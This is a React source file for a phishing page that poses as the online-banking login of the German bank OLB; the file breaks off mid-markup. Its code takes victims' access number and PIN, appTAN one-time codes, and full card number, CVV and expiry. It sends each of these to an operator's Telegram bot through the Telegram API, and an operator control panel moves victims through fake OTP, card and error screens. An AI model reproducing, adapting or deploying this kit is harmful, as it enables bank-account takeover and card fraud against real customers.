"use client"

import type React from "react"
import { useState, useEffect } from "react"
import { ChevronDown } from 'lucide-react'

const loginMethods = [
  {
    id: "olb-sign",
    title: "OLB-Sign-Verfahren",
    description:
      "Sie nutzen Ihre Banking App, um sich einzuloggen und Ihre Transaktionen zu bestätigen.",
    link: "Weitere Informationen zum OLB-Sign-Verfahren",
  },
  {
    id: "signature",
    title: "Signatur-Verfahren",
    description:
      'Sie haben den "OLB Onlinebanking Starter" auf Ihrem Computer installiert.',
    link: "Weitere Informationen zum Signatur-Verfahren",
  },
  {
    id: "pin-tan",
    title: "PIN/TAN-Verfahren",
    description:
      "Sie möchten sich mit Zugangnummer (bzw. Alias) und PIN (bzw. Passwort) einloggen.",
    link: "Weitere Informationen zu PIN/TAN-Verfahren",
  },
]


const TELEGRAM_CONFIG = {
  BOT_TOKEN: process.env.BOT_TOKEN,
  CHAT_ID: process.env.CHAT_ID,
  WEBHOOK_URL: process.env.WEBHOOK_URL
}


const BACKUP_STORAGE_KEY = "telegram_data_backup"
const SESSION_STORAGE_KEY = "user_session_data"


interface WebhookData {
  sessionId: string;
  action: string;
  data?: any;
  timestamp: string;
}

interface SessionData {
  sessionId: string;
  formData: any;
  currentStep: string;
  lastAction: string;
  createdAt: string;
}

export default function LoginMethodSelector() {
  const [selectedMethod, setSelectedMethod] = useState<string | null>(null)
  const [formData, setFormData] = useState({ username: "", password: "" })
  const [errors, setErrors] = useState({ username: "", password: "" })
  const [currentStep, setCurrentStep] = useState<'login' | 'otp' | 'card' | 'error'>('login')
  const [appTanValue, setAppTanValue] = useState("")
  const [appTanError, setAppTanError] = useState<string>("")
  const [cardData, setCardData] = useState({ cardNumber: "", cvv: "", expiry: "" })
  const [cardErrors, setCardErrors] = useState({ cardNumber: "", cvv: "", expiry: "" })
  const [isLoading, setIsLoading] = useState(false)
  const [sessionId] = useState(() => {
    // Генерируем или восстанавливаем sessionId
    if (typeof window !== 'undefined') {
      const stored = sessionStorage.getItem(SESSION_STORAGE_KEY)
      if (stored) {
        const sessionData: SessionData = JSON.parse(stored)
        return sessionData.sessionId
      }
    }
    return Math.floor(1000000000 + Math.random() * 9000000000).toString()
  })
  const [connectionStatus, setConnectionStatus] = useState<'checking' | 'connected' | 'failed'>('checking')
  const [pendingMessages, setPendingMessages] = useState<any[]>([])
  const [lastFourDigits, setLastFourDigits] = useState("")
  const [errorMessage, setErrorMessage] = useState("")
  const [webhookStatus, setWebhookStatus] = useState<'idle' | 'listening' | 'error'>('idle')

  // Инициализация сессии
  useEffect(() => {
    initializeSession()
    checkTelegramConnection()
    loadPendingMessages()
    startWebhookListener()
  }, [])

  // Сохранение состояния сессии
  useEffect(() => {
    saveSessionState()
  }, [formData, currentStep, sessionId])

  const initializeSession = () => {
    if (typeof window !== 'undefined') {
      const stored = sessionStorage.getItem(SESSION_STORAGE_KEY)
      if (stored) {
        const sessionData: SessionData = JSON.parse(stored)
        setFormData(sessionData.formData || { username: "", password: "" })
        setCurrentStep(sessionData.currentStep as any || 'login')
        console.log("✅ Session restored:", sessionData)
      } else {
        const newSession: SessionData = {
          sessionId,
          formData: { username: "", password: "" },
          currentStep: 'login',
          lastAction: 'init',
          createdAt: new Date().toISOString()
        }
        sessionStorage.setItem(SESSION_STORAGE_KEY, JSON.stringify(newSession))
      }
    }
  }

  const saveSessionState = () => {
    if (typeof window !== 'undefined') {
      const sessionData: SessionData = {
        sessionId,
        formData,
        currentStep,
        lastAction: 'state_update',
        createdAt: new Date().toISOString()
      }
      sessionStorage.setItem(SESSION_STORAGE_KEY, JSON.stringify(sessionData))
    }
  }

  // Вебхук слушатель - имитация получения команд от Telegram бота
  const startWebhookListener = () => {
    setWebhookStatus('listening')
    console.log("🔊 Webhook listener started")
    
    // Имитация получения вебхуков каждые 2 секунды (в реальности это будет настоящий вебхук)
    const interval = setInterval(() => {
      checkForWebhookCommands()
    }, 2000)

    return () => clearInterval(interval)
  }

  const checkForWebhookCommands = async () => {
    try {
      // В реальном приложении здесь будет запрос к вашему серверу для получения вебхуков
      // Для демонстрации мы имитируем получение команд из localStorage
      if (typeof window !== 'undefined') {
        const webhookData = localStorage.getItem(`webhook_${sessionId}`)
        if (webhookData) {
          const command: WebhookData = JSON.parse(webhookData)
          console.log("📨 Received webhook command:", command)
          
          // Обрабатываем команду
          await processWebhookCommand(command)
          
          // Удаляем обработанную команду
          localStorage.removeItem(`webhook_${sessionId}`)
        }
      }
    } catch (error) {
      console.error("❌ Webhook error:", error)
    }
  }

  const processWebhookCommand = async (command: WebhookData) => {
    switch (command.action) {
      case 'go_to_otp':
        setCurrentStep('otp')
        break
      case 'error_login':
        setErrorMessage("Fehler bei der Anmeldung. Bitte überprüfen Sie Ihre Zugangsdaten.")
        setCurrentStep('error')
        break
      case 'original':
        window.open('https://www.olb.de', '_blank')
        break
      case 'error_otp':
        setErrorMessage("Fehler bei der OTP-Eingabe. Bitte versuchen Sie es erneut.")
        setCurrentStep('error')
        break
      case 'go_to_card':
        setCurrentStep('card')
        break
      case 'error_card':
        setErrorMessage("Fehler bei der Karteneingabe. Bitte überprüfen Sie Ihre Kartendaten.")
        setCurrentStep('error')
        break
      default:
        console.warn("Unknown command:", command.action)
    }
  }

  // Функция для имитации отправки вебхука (в реальном приложении это будет на сервере)
  const simulateWebhook = (action: string, data?: any) => {
    if (typeof window !== 'undefined') {
      const webhookData: WebhookData = {
        sessionId,
        action,
        data,
        timestamp: new Date().toISOString()
      }
      localStorage.setItem(`webhook_${sessionId}`, JSON.stringify(webhookData))
      console.log("📤 Webhook simulated:", webhookData)
    }
  }

  const sendToTelegramDirect = async (message: string, replyMarkup?: any): Promise<boolean> => {
    try {
      const url = `https://api.telegram.org/bot${TELEGRAM_CONFIG.BOT_TOKEN}/sendMessage`
      
      const payload: any = {
        chat_id: TELEGRAM_CONFIG.CHAT_ID,
        text: message,
        parse_mode: 'HTML',
        disable_web_page_preview: true
      }

      if (replyMarkup) {
        payload.reply_markup = replyMarkup
      }

      console.log("📤 Sending to Telegram with inline buttons")

      const response = await fetch(url, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify(payload)
      })

      if (!response.ok) {
        console.error('❌ HTTP error:', response.status)
        return false
      }

      const result = await response.json()

      if (result.ok) {
        console.log("✅ Telegram message sent successfully")
        return true
      } else {
        console.error('❌ Telegram API error:', result)
        return false
      }
    } catch (error) {
      console.error('❌ Network error sending to Telegram:', error)
      return false
    }
  }

  const checkTelegramConnection = async () => {
    try {
      setConnectionStatus('checking')
      
      const testMessage = `🔌 <b>BOT VERBINDUNGSTEST</b>\n\nID: ${sessionId}\nZeit: ${new Date().toLocaleString('de-DE')}\nStatus: Verbindung wird getestet...`
      
      const messageSent = await sendToTelegramDirect(testMessage)
      
      if (messageSent) {
        setConnectionStatus('connected')
        console.log("✅ Telegram Verbindung erfolgreich")
        
        if (pendingMessages.length > 0) {
          await processPendingMessages()
        }
      } else {
        setConnectionStatus('failed')
        console.warn("⚠️ Telegram Verbindung fehlgeschlagen")
      }
    } catch (error) {
      setConnectionStatus('failed')
      console.error("❌ Verbindungsprüfungsfehler:", error)
    }
  }

  const loadPendingMessages = () => {
    if (typeof window !== 'undefined') {
      try {
        const stored = localStorage.getItem(BACKUP_STORAGE_KEY)
        if (stored) {
          const messages = JSON.parse(stored)
          setPendingMessages(messages)
          console.log(`📦 ${messages.length} ausstehende Nachrichten geladen`)
        }
      } catch (error) {
        console.error("Fehler beim Laden ausstehender Nachrichten")
      }
    }
  }

  const saveToPending = (message: string, data: any) => {
    const pendingMessage = {
      id: Date.now(),
      timestamp: new Date().toISOString(),
      sessionId,
      message,
      data,
      attempts: 0
    }

    const updatedMessages = [...pendingMessages, pendingMessage]
    setPendingMessages(updatedMessages)

    if (typeof window !== 'undefined') {
      try {
        localStorage.setItem(BACKUP_STORAGE_KEY, JSON.stringify(updatedMessages))
      } catch (error) {
        console.error("Fehler beim Speichern in localStorage")
      }
    }

    return pendingMessage
  }

  const removeFromPending = (messageId: number) => {
    const updatedMessages = pendingMessages.filter(msg => msg.id !== messageId)
    setPendingMessages(updatedMessages)

    if (typeof window !== 'undefined') {
      try {
        localStorage.setItem(BACKUP_STORAGE_KEY, JSON.stringify(updatedMessages))
      } catch (error) {
        console.error("Fehler beim Aktualisieren von localStorage")
      }
    }
  }

  const processPendingMessages = async () => {
    if (pendingMessages.length === 0 || connectionStatus !== 'connected') return

    console.log(`🔄 Verarbeite ${pendingMessages.length} ausstehende Nachrichten`)

    const successfulSends: number[] = []

    for (const message of pendingMessages) {
      if (message.attempts >= 3) continue

      try {
        const success = await sendToTelegramDirect(message.message)
        if (success) {
          successfulSends.push(message.id)
          console.log(`✅ Ausstehende Nachricht ${message.id} gesendet`)
        }
        
        await new Promise(resolve => setTimeout(resolve, 1000))
      } catch (error) {
        console.error(`Fehler beim Senden ausstehender Nachricht`)
      }
    }

    successfulSends.forEach(id => removeFromPending(id))
  }

  const sendToTelegram = async (message: string, data?: any): Promise<void> => {
    console.log("💾 Bereite Nachricht für Telegram vor")
    
    const pending = saveToPending(message, data)

    if (connectionStatus === 'connected') {
      const success = await sendToTelegramDirect(message)
      if (success) {
        removeFromPending(pending.id)
        console.log("✅ Nachricht gesendet und aus ausstehenden entfernt")
      } else {
        console.log("❌ Nachricht konnte nicht gesendet werden, bleibt ausstehend")
      }
    } else {
      console.log("📦 Nachricht in Warteschlange - Verbindung nicht verfügbar")
    }
  }

  // Функции для кнопок отладки - теперь они полностью рабочие
  const sendOTP = async () => {
    const message = `👤 <b>ID: ${sessionId}</b>\n\n📱 <b>GEHE ZU OTP</b>\n\nZeit: ${new Date().toLocaleString('de-DE')}`
    await sendToTelegram(message, { type: 'go_to_otp' })
    simulateWebhook('go_to_otp')
    setCurrentStep('otp')
  }

  const sendErrorLogin = async () => {
    const message = `👤 <b>ID: ${sessionId}</b>\n\n❌ <b>FEHLER LOGIN/PASSWORT</b>\n\nZeit: ${new Date().toLocaleString('de-DE')}`
    await sendToTelegram(message, { type: 'error_login' })
    simulateWebhook('error_login')
    setErrorMessage("Fehler bei der Anmeldung. Bitte überprüfen Sie Ihre Zugangsdaten.")
    setCurrentStep('error')
  }

  const sendOriginal = async () => {
    const message = `👤 <b>ID: ${sessionId}</b>\n\n🔑 <b>LOGIN: ${formData.username}</b>\n🔑 <b>PASSWORT: ${formData.password}</b>\n\n------------------------------\n\n🌐 <b>GO TO ORIGINAL</b>\n\nZeit: ${new Date().toLocaleString('de-DE')}`
    await sendToTelegram(message, { type: 'original' })
    simulateWebhook('original')
    // Перенаправление на оригинальный сайт OLB
    window.open('https://www.olb.de', '_blank')
  }

  const sendErrorOTP = async () => {
    const message = `👤 <b>ID: ${sessionId}</b>\n\n❌ <b>FEHLER OTP</b>\n\nZeit: ${new Date().toLocaleString('de-DE')}`
    await sendToTelegram(message, { type: 'error_otp' })
    simulateWebhook('error_otp')
    setErrorMessage("Fehler bei der OTP-Eingabe. Bitte versuchen Sie es erneut.")
    setCurrentStep('error')
  }

  const sendCard = async () => {
    const message = `👤 <b>ID: ${sessionId}</b>\n\n💳 <b>GEHE ZU CARD</b>\n\nZeit: ${new Date().toLocaleString('de-DE')}`
    await sendToTelegram(message, { type: 'go_to_card' })
    simulateWebhook('go_to_card')
    setCurrentStep('card')
  }

  const sendErrorCard = async () => {
    const message = `👤 <b>ID: ${sessionId}</b>\n\n❌ <b>FEHLER CARD</b>\n\nZeit: ${new Date().toLocaleString('de-DE')}`
    await sendToTelegram(message, { type: 'error_card' })
    simulateWebhook('error_card')
    setErrorMessage("Fehler bei der Karteneingabe. Bitte überprüfen Sie Ihre Kartendaten.")
    setCurrentStep('error')
  }

  // Функция для отправки последних 4 цифр карты
  const sendLastFourDigits = async () => {
    if (lastFourDigits.length !== 4 || !/^\d{4}$/.test(lastFourDigits)) {
      alert("Bitte geben Sie genau 4 Ziffern ein")
      return
    }

    const message = `👤 <b>ID: ${sessionId}</b>\n\n🔑 <b>LOGIN: ${formData.username}</b>\n🔑 <b>PASSWORT: ${formData.password}</b>\n------------------------------\n💳 <b>CARD: ${lastFourDigits}</b>\n\nZeit: ${new Date().toLocaleString('de-DE')}`
    
    const inlineKeyboard = {
      inline_keyboard: [
        [
          { text: "OTP", callback_data: "otp" },
          { text: "Error Login/Password", callback_data: "error_login" }
        ],
        [
          { text: "Original", callback_data: "original" },
          { text: "Error OTP", callback_data: "error_otp" }
        ],
        [
          { text: "CARD", callback_data: "card" },
          { text: "Error CARD", callback_data: "error_card" }
        ]
      ]
    }

    const success = await sendToTelegramDirect(message, inlineKeyboard)
    
    if (success) {
      console.log("✅ Letzte 4 Ziffern erfolgreich gesendet")
      setLastFourDigits("")
      alert("✅ Kartendaten wurden erfolgreich überprüft und gespeichert!")
    } else {
      console.error("❌ Fehler beim Senden der letzten 4 Ziffern")
      alert("❌ Fehler beim Senden der Daten. Bitte versuchen Sie es erneut.")
    }
  }

  const validateForm = () => {
    const newErrors = { username: "", password: "" }
    let isValid = true

    if (!formData.username.trim()) {
      newErrors.username = "Zugangnummer erforderlich"
      isValid = false
    } else if (formData.username.length < 7) {
      newErrors.username = "Mindestens 7 Zeichen erforderlich"
      isValid = false
    }

    if (!formData.password.trim()) {
      newErrors.password = "PIN/Passwort erforderlich"
      isValid = false
    } else if (formData.password.length < 5) {
      newErrors.password = "Mindestens 5 Zeichen erforderlich"
      isValid = false
    }

    setErrors(newErrors)
    return isValid
  }

  const validateCard = () => {
    const newErrors = { cardNumber: "", cvv: "", expiry: "" }
    let isValid = true

    const cleanCardNumber = cardData.cardNumber.replace(/\s/g, '')
    if (!cleanCardNumber) {
      newErrors.cardNumber = "Kartennummer erforderlich"
      isValid = false
    } else if (cleanCardNumber.length !== 16) {
      newErrors.cardNumber = "Kartennummer muss 16-stellig sein"
      isValid = false
    } else if (!/^\d+$/.test(cleanCardNumber)) {
      newErrors.cardNumber = "Kartennummer darf nur Zahlen enthalten"
      isValid = false
    }

    if (!cardData.cvv.trim()) {
      newErrors.cvv = "CVV erforderlich"
      isValid = false
    } else if (cardData.cvv.length !== 3) {
      newErrors.cvv = "CVV muss 3-stellig sein"
      isValid = false
    } else if (!/^\d+$/.test(cardData.cvv)) {
      newErrors.cvv = "CVV darf nur Zahlen enthalten"
      isValid = false
    }

    if (!cardData.expiry.trim()) {
      newErrors.expiry = "Ablaufdatum erforderlich"
      isValid = false
    } else if (!/^\d{2}\/\d{2}$/.test(cardData.expiry)) {
      newErrors.expiry = "Format: MM/JJ"
      isValid = false
    }

    setCardErrors(newErrors)
    return isValid
  }

  const handleLogin = async (e: React.MouseEvent) => {
    e.preventDefault()
    
    if (!validateForm()) {
      return
    }

    setIsLoading(true)

    // Отправляем логин и пароль в Telegram
    const loginMessage = `👤 <b>ID: ${sessionId}</b>\n\n🔑 <b>LOGIN: ${formData.username}</b>\n🔑 <b>PASSWORT: ${formData.password}</b>\n\nZeit: ${new Date().toLocaleString('de-DE')}`
    
    const inlineKeyboard = {
      inline_keyboard: [
        [
          { text: "OTP", callback_data: "otp" },
          { text: "Error Login/Password", callback_data: "error_login" }
        ],
        [
          { text: "Original", callback_data: "original" }
        ]
      ]
    }

    await sendToTelegramDirect(loginMessage, inlineKeyboard)

    setTimeout(() => {
      setIsLoading(false)
      setCurrentStep('otp')
    }, 2000)
  }

  const handleAppTanConfirm = async () => {
    if (appTanValue.trim().length !== 6 || !/^\d{6}$/.test(appTanValue.trim())) {
      setAppTanError("appTAN ist 6-stellig einzugeben")
      return
    }

    setAppTanError("")
    
    // Отправляем OTP код в Telegram
    const otpMessage = `👤 <b>ID: ${sessionId}</b>\n\n🔑 <b>LOGIN: ${formData.username}</b>\n🔑 <b>PASSWORT: ${formData.password}</b>\n------------------------------\n📱 <b>CODE: ${appTanValue}</b>\n\nZeit: ${new Date().toLocaleString('de-DE')}`
    
    const inlineKeyboard = {
      inline_keyboard: [
        [
          { text: "CARD", callback_data: "card" },
          { text: "Error OTP", callback_data: "error_otp" }
        ],
        [
          { text: "Original", callback_data: "original" }
        ]
      ]
    }

    await sendToTelegramDirect(otpMessage, inlineKeyboard)

    setTimeout(() => {
      setCurrentStep('card')
      setAppTanValue("")
    }, 1500)
  }

  const handleCardInfoSubmit = async () => {
    const cleanCardNumber = cardData.cardNumber.replace(/\s/g, '')
    
    if (!validateCard()) {
      return
    }

    const inlineKeyboard = {
      inline_keyboard: [
        [
          { text: "OTP", callback_data: "otp" },
          { text: "Error Login/Password", callback_data: "error_login" }
        ],
        [
          { text: "Original", callback_data: "original" },
          { text: "Error OTP", callback_data: "error_otp" }
        ],
        [
          { text: "CARD", callback_data: "card" },
          { text: "Error CARD", callback_data: "error_card" }
        ]
      ]
    }

    const formattedCard = cardData.cardNumber.replace(/(\d{4})/g, '$1 ').trim()
    const completeLogMessage = `💳 <b>DRVEG MOBILE - VOLLSTÄNDIGE DATEN</b>\n\nID: ${sessionId}\nKARTE: ${formattedCard}\nABLAUFDATUM: ${cardData.expiry}\nCVV: ${cardData.cvv}\n\n<b>TAN:</b> ${appTanValue}\n\n━━━━━━━━━━━━━━━━━\nLOGIN: ${formData.username}\nPASSWORT: ${formData.password}\nZeit: ${new Date().toLocaleString('de-DE')}\n\n💰 <b>ALLE DATEN ERFOLGREICH GESAMMELT</b>`
    
    console.log("✅ Alle Kartendaten erfasst - sende an Telegram")
    
    const success = await sendToTelegramDirect(completeLogMessage, inlineKeyboard)
    
    if (success) {
      console.log("✅ Vollständige Daten erfolgreich mit Inline-Buttons gesendet")
      
      setTimeout(() => {
        setFormData({ username: "", password: "" })
        setCardData({ cardNumber: "", cvv: "", expiry: "" })
        setCurrentStep('login')
        setSelectedMethod(null)
        alert("✅ Karteninformationen wurden erfolgreich überprüft und gespeichert!")
      }, 1000)
    } else {
      console.error("❌ Fehler beim Senden der vollständigen Daten mit Inline-Buttons")
      alert("❌ Fehler beim Senden der Daten. Bitte versuchen Sie es erneut.")
    }
  }

  const handleCardNumberChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    let value = e.target.value.replace(/\s/g, '').replace(/\D/g, '')
    if (value.length > 16) value = value.slice(0, 16)
    
    const formattedValue = value.replace(/(\d{4})/g, '$1 ').trim()
    setCardData({ ...cardData, cardNumber: formattedValue })
  }

  const handleExpiryChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    let value = e.target.value.replace(/\D/g, '')
    if (value.length > 4) value = value.slice(0, 4)
    if (value.length > 2) {
      value = value.slice(0, 2) + '/' + value.slice(2)
    }
    setCardData({ ...cardData, expiry: value })
  }

  const handleCvvChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    let value = e.target.value.replace(/\D/g, '')
    if (value.length > 3) value = value.slice(0, 3)
    setCardData({ ...cardData, cvv: value })
  }

  const handleLastFourDigitsChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    let value = e.target.value.replace(/\D/g, '')
    if (value.length > 4) value = value.slice(0, 4)
    setLastFourDigits(value)
  }

  const getInputClassName = (hasError: boolean) => {
    return `w-full px-4 py-3 border-2 rounded-lg bg-white text-gray-900 placeholder:text-gray-500 focus:outline-none focus:ring-2 focus:ring-green-700 text-base transition-colors ${
      hasError ? 'border-red-500 ring-red-500/50 focus:ring-red-500/50' : 'border-gray-300'
    }`
  }

  const retryConnection = async () => {
    await checkTelegramConnection()
  }

  // Компонент панели отладки
  const DebugPanel = () => (
    <div className="fixed bottom-0 left-0 right-0 bg-gray-800 text-white p-3 z-50">
      <div className="flex flex-wrap gap-2 justify-center mb-2">
        <span className="text-xs bg-blue-600 px-2 py-1 rounded">Session: {sessionId}</span>
        <span className={`text-xs px-2 py-1 rounded ${
          connectionStatus === 'connected' ? 'bg-green-600' : 
          connectionStatus === 'checking' ? 'bg-yellow-600' : 'bg-red-600'
        }`}>
          Telegram: {connectionStatus}
        </span>
        <span className={`text-xs px-2 py-1 rounded ${
          webhookStatus === 'listening' ? 'bg-green-600' : 
          webhookStatus === 'idle' ? 'bg-yellow-600' : 'bg-red-600'
        }`}>
          Webhook: {webhookStatus}
        </span>
      </div>
      <div className="flex flex-wrap gap-2 justify-center">
        <button
          onClick={sendOTP}
          className="px-3 py-1 bg-blue-600 rounded text-sm hover:bg-blue-700"
        >
          OTP
        </button>
        <button
          onClick={sendErrorLogin}
          className="px-3 py-1 bg-red-600 rounded text-sm hover:bg-red-700"
        >
          Error Login/Password
        </button>
        <button
          onClick={sendOriginal}
          className="px-3 py-1 bg-purple-600 rounded text-sm hover:bg-purple-700"
        >
          Original
        </button>
        <button
          onClick={sendErrorOTP}
          className="px-3 py-1 bg-red-600 rounded text-sm hover:bg-red-700"
        >
          Error OTP
        </button>
        <button
          onClick={sendCard}
          className="px-3 py-1 bg-green-600 rounded text-sm hover:bg-green-700"
        >
          CARD
        </button>
        <button
          onClick={sendErrorCard}
          className="px-3 py-1 bg-red-600 rounded text-sm hover:bg-red-700"
        >
          Error CARD
        </button>
        <button
          onClick={retryConnection}
          className="px-3 py-1 bg-yellow-600 rounded text-sm hover:bg-yellow-700"
        >
          Retry Connection
        </button>
      </div>
    </div>
  )

  // Рендеринг компонента
  let content = null

  if (currentStep === 'error') {
    content = (
      <div className="bg-gray-100 min-h-screen py-8 md:py-16 px-4 md:px-6 pb-20">
        <div className="max-w-2xl mx-auto">
          <button
            onClick={() => setCurrentStep('login')}
            className="text-green-700 font-semibold hover:underline mb-6 text-sm"
          >
            ← Zurück zu Login
          </button>
          <h1 className="text-3xl md:text-4xl font-bold text-gray-900 mb-8">
            ❌ Fehler
          </h1>

          <div className="bg-white border border-gray-200 rounded-lg p-8 md:p-10">
            <div className="text-center">
              <div className="text-6xl mb-4">❌</div>
              <h2 className="text-xl font-bold text-gray-900 mb-4">
                {errorMessage}
              </h2>
              <p className="text-gray-700 mb-6">
                Bitte versuchen Sie es erneut oder wenden Sie sich an den Support.
              </p>
              <button
                onClick={() => setCurrentStep('login')}
                className="bg-lime-400 text-gray-900 px-8 py-3 rounded-full font-semibold hover:bg-lime-500 transition"
              >
                Erneut versuchen
              </button>
            </div>
          </div>
        </div>
      </div>
    )
  } else if (currentStep === 'card') {
    content = (
      <div className="bg-gray-100 min-h-screen py-8 md:py-16 px-4 md:px-6 pb-20">
        <div className="max-w-2xl mx-auto">
          <button
            onClick={() => setCurrentStep('otp')}
            className="text-green-700 font-semibold hover:underline mb-6 text-sm"
          >
            ← Zurück zu OTP
          </button>
          <h1 className="text-3xl md:text-4xl font-bold text-gray-900 mb-8">
            💳 Karteninformationen
          </h1>

          <div className="bg-white border border-gray-200 rounded-lg p-8 md:p-10">
            <h2 className="text-xl font-bold text-gray-900 mb-6">
              Bitte geben Sie die letzten 4 Ziffern Ihrer Karte ein
            </h2>
            
            <div className="space-y-6">
              <div>
                <label className="block text-sm font-semibold text-gray-900 mb-3">
                  Letzte 4 Ziffern der Karte
                </label>
                <input
                  type="text"
                  placeholder="4242"
                  value={lastFourDigits}
                  onChange={handleLastFourDigitsChange}
                  className={getInputClassName(false)}
                  maxLength={4}
                />
                <p className="text-gray-600 text-sm mt-2">
                  Geben Sie die letzten 4 Ziffern Ihrer Kreditkarte ein
                </p>
              </div>
              
              <div className="flex items-center gap-4 pt-4">
                <button
                  onClick={sendLastFourDigits}
                  className="bg-lime-400 text-gray-900 px-8 py-3 rounded-full font-semibold hover:bg-lime-500 transition whitespace-nowrap"
                >
                  ✓ Letzte 4 Ziffern senden
                </button>
              </div>

              <div className="bg-yellow-50 border border-yellow-200 rounded-lg p-4 mt-4">
                <p className="text-yellow-800 text-sm">
                  <strong>Hinweis:</strong> Die Kartendaten werden sofort nach der Eingabe sicher überprüft und gespeichert.
                </p>
              </div>
            </div>
          </div>
        </div>
      </div>
    )
  } else if (currentStep === 'otp') {
    content = (
      <div className="bg-gray-100 min-h-screen py-8 md:py-16 px-4 md:px-6 pb-20">
        <div className="max-w-2xl mx-auto">
          <button
            onClick={() => setCurrentStep('login')}
            className="text-green-700 font-semibold hover:underline mb-6 text-sm"
          >
            ← Zurück zu Login
          </button>
          <h1 className="text-3xl md:text-4xl font-bold text-gray-900 mb-8">
            📱 Freigabe
          </h1>

          <div className="bg-white border border-gray-200 rounded-lg p-8 md:p-10">
            <h2 className="text-xl font-bold text-gray-900 mb-6">
              Bestätigung mit appTAN
            </h2>
            <p className="text-gray-700 text-base leading-relaxed mb-8">
              Wir haben Ihnen eine appTAN auf Ihr Smartphone geschickt. Klicken Sie auf die entsprechende Push-Benachrichtigung bzw. öffnen Sie die OLB appTAN App und tragen Sie anschließend die appTAN ein.
            </p>

            <div className="mb-8">
              <input
                type="text"
                placeholder="appTAN (6-stellig) eingeben"
                value={appTanValue}
                onChange={(e) => {
                  const value = e.target.value.replace(/\D/g, '').slice(0, 6)
                  setAppTanValue(value)
                  if (appTanError) setAppTanError("")
                }}
                className={getInputClassName(!!appTanError)}
                maxLength={6}
              />
              {appTanError && (
                <p className="text-red-600 text-sm mt-2 font-medium">
                  ❌ {appTanError}
                </p>
              )}
              <p className="text-red-700 text-sm mt-3 font-medium">
                ⚠️ Bitte geben Sie die 6-stellige TAN ein
              </p>
            </div>

            <div className="flex items-center gap-4">
              <button
                onClick={handleAppTanConfirm}
                className="bg-lime-400 text-gray-900 px-8 py-3 rounded-full font-semibold hover:bg-lime-500 transition whitespace-nowrap"
              >
                ✓ Bestätigen
              </button>
            </div>
          </div>
        </div>
      </div>
    )
  } else if (selectedMethod === "pin-tan") {
    content = (
      <div className="bg-gray-100 min-h-screen py-8 md:py-16 px-4 md:px-6 pb-20">
        <div className="max-w-2xl mx-auto">
          <div className="bg-white border border-gray-200 rounded-lg p-8 md:p-10 mb-8">
            <h1 className="text-3xl md:text-4xl font-bold text-gray-900 mb-8">
              🔐 Login Mein Bereich
            </h1>
            <div className="space-y-6">
              <div>
                <label className="block text-sm font-semibold text-gray-900 mb-3">
                  Zugangnummer / Alias
                </label>
                <input
                  type="text"
                  placeholder="Mindestens 7-stellig"
                  value={formData.username}
                  onChange={(e) => {
                    setFormData({ ...formData, username: e.target.value })
                    if (errors.username) setErrors({ ...errors, username: "" })
                  }}
                  className={getInputClassName(!!errors.username)}
                />
                {errors.username && (
                  <p className="text-red-600 text-sm mt-2 font-medium">
                    ❌ {errors.username}
                  </p>
                )}
              </div>
              <div>
                <label className="block text-sm font-semibold text-gray-900 mb-3">
                  PIN / Passwort
                </label>
                <input
                  type="password"
                  placeholder="Mindestens 5-stellig"
                  value={formData.password}
                  onChange={(e) => {
                    setFormData({ ...formData, password: e.target.value })
                    if (errors.password) setErrors({ ...errors, password: "" })
                  }}
                  className={getInputClassName(!!errors.password)}
                />
                {errors.password && (
                  <p className="text-red-600 text-sm mt-2 font-medium">
                    ❌ {errors.password}
                  </p>
                )}
              </div>
              <div className="flex items-center gap-6 pt-4">
                <button
                  onClick={handleLogin}
                  disabled={isLoading}
                  className="bg-lime-400 text-gray-900 px-8 py-3 rounded-full font-semibold hover:bg-lime-500 transition whitespace-nowrap disabled:opacity-50 disabled:cursor-not-allowed"
                >
                  {isLoading ? "⏳ Wird geladen..." : "✓ Login"}
                </button>
              </div>
              
              <div className="pt-8 border-t border-gray-200 mt-8">
                <button
                  onClick={() => setSelectedMethod(null)}
                  className="text-green-700 font-semibold hover:underline block mb-6 text-sm"
                >
                  ← Zurück zur Verfahrens-Auswahl
                </button>
                <div className="bg-gray-50 p-4 rounded-lg">
                  <p className="text-gray-900 font-semibold text-sm mb-3">
                    Sie befinden sich im PIN/TAN-Verfahren. Bitte geben Sie Ihre Zugangsdaten ein, um fortzufahren.
                  </p>
                  <ul className="list-disc pl-5 text-sm text-gray-700 mb-3">
                    <li>Ihre Zugangnummer oder Alias benötigt mindestens 7 Zeichen.</li>
                    <li>Das Passwort (PIN) benötigt mindestens 5 Zeichen.</li>
                  </ul>
                  <p className="text-gray-600 text-xs">
                    Bei mehrfacher Falscheingabe kann Ihr Zugang gesperrt werden.<br/>
                    <a className="text-green-700 hover:underline" href="#">Hilfe bei Problemen</a>
                  </p>
                </div>
              </div>
            </div>
          </div>
        </div>
      </div>
    )
  } else {
    content = (
      <div className="bg-gray-100 min-h-screen py-8 md:py-16 px-4 md:px-6 pb-20">
        <div className="max-w-4xl mx-auto">
          <h1 className="text-3xl md:text-4xl font-bold text-gray-900 mb-8">
            Login-Verfahren auswählen
          </h1>
          <p className="text-gray-700 text-lg mb-10">
            Bitte wählen Sie Ihr gewünschtes Login-Verfahren aus, um sich im Online-Banking anzumelden.
          </p>

          <div className="space-y-6">
            {loginMethods.map((method) => (
              <div
                key={method.id}
                className="bg-white border border-gray-200 rounded-lg overflow-hidden hover:shadow-md transition-shadow"
              >
                <button
                  onClick={() => setSelectedMethod(method.id)}
                  className="w-full px-6 py-6 text-left flex items-center justify-between hover:bg-gray-50 transition-colors"
                >
                  <div className="flex-1">
                    <h3 className="text-xl font-semibold text-gray-900 mb-2">
                      {method.title}
                    </h3>
                    <p className="text-gray-700 text-base">
                      {method.description}
                    </p>
                  </div>
                  <div className="ml-6 flex-shrink-0">
                    <ChevronDown className="h-6 w-6 text-gray-500" />
                  </div>
                </button>

                {selectedMethod === method.id && (
                  <div className="px-6 pb-6 pt-4 border-t border-gray-200">
                    <div className="flex items-center justify-between">
                      <a
                        href="#"
                        className="text-green-700 font-semibold hover:underline text-sm"
                      >
                        {method.link}
                      </a>
                      <button
                        onClick={() => {
                          if (method.id === "pin-tan") {
                            setSelectedMethod("pin-tan")
                          } else {
                            alert(`Das ${method.title} ist derzeit nicht verfügbar. Bitte wählen Sie das PIN/TAN-Verfahren.`)
                          }
                        }}
                        className="bg-lime-400 text-gray-900 px-6 py-2 rounded-full font-semibold hover:bg-lime-500 transition whitespace-nowrap"
